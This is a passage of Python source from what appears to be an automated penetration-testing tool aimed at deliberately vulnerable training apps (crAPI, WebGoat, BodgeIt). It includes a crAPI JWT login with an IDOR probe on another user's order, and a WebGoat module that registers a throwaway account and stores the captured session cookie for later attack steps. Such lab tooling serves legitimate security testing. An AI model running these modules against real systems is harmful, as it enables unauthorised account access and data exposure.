            victim = em.group(1) if em else "present"
            if victim and victim.lower() != email.lower():
                idor_note = f"; IDOR orders/1 → {victim}"
        return ExploitResult(
            module="login",
            success=True,
            proof=(
                f"crAPI JWT login as {email} (role={role or 'user'})"
                f"{idor_note}"
            ),
            artifacts={
                "email": email,
                "role": role,
                "token_len": str(len(token)),
                "idor_order": idor_note,
                "endpoint": login_url,
            },
            severity="critical",
            app_class="crapi",
        )
    return ExploitResult(
        module="login",
        success=False,
        proof="crAPI JWT login not confirmed",
        severity="high",
        app_class="crapi",
    )


BODGEIT_MODULES: dict[str, ModuleFn] = {
    "login": attack_bodgeit_login,
    "xss": attack_bodgeit_xss,
}


def attack_webgoat_login(base_url: str) -> ExploitResult:
    """WebGoat register.mvc + login → start.mvc lesson access."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    # Normalize to /WebGoat install prefix.
    if "/webgoat" in origin.lower() + base_url.lower():
        wg_base = urljoin(origin.rstrip("/") + "/", "WebGoat/")
        if "/WebGoat" in base_url:
            parsed = urlparse(base_url)
            # keep path prefix through WebGoat
            parts = [p for p in (parsed.path or "").split("/") if p]
            if parts and parts[0].lower() == "webgoat":
                wg_base = f"{parsed.scheme}://{parsed.netloc}/WebGoat/"
    else:
        wg_base = urljoin(origin.rstrip("/") + "/", "WebGoat/")
    user = f"blazar{uuid.uuid4().hex[:6]}"
    password = "Blazar1!"
    reg_url = urljoin(wg_base, "register.mvc")
    st, body, final = session.post_form(
        reg_url,
        {
            "username": user,
            "password": password,
            "matchingPassword": password,
            "agree": "agree",
        },
        referer=urljoin(wg_base, "registration"),
    )
    ok = (
        "start.mvc" in (final or "").lower()
        or "start.mvc" in (body or "").lower()
        or ("lesson" in (body or "").lower() and "webgoat" in (body or "").lower())
    )
    if not ok:
        # try login for existing
        login_url = urljoin(wg_base, "login")
        st, body, final = session.post_form(
            login_url,
            {"username": user, "password": password},
            referer=login_url,
        )
        ok = "start.mvc" in (final or "").lower() or "logout" in (body or "").lower()
    if ok:
        cookie = session.cookie_header()
        if cookie:
            os.environ["SESSION_COOKIE"] = cookie
        return ExploitResult(
            module="login",
            success=True,
            proof=(
                f"WebGoat register/login as {user!r} — start.mvc / lesson surface proven"
            ),
            artifacts={
                "user": user,
                "final_url": (final or "")[:220],
                "endpoint": reg_url,
            },
            severity="high",
            app_class="webgoat",
        )
    return ExploitResult(
        module="login",
        success=False,
        proof=f"WebGoat login not confirmed (status={st})",
        severity="medium",
        app_class="webgoat",
    )


CRAPI_MODULES: dict[str, ModuleFn] = {
    "login": attack_crapi_login,
    "sqli": attack_crapi_login,
}

WEBGOAT_MODULES: dict[str, ModuleFn] = {
    "login": attack_webgoat_login,
}

# auto = login then stop (prove access); chain via recipes for the rest.
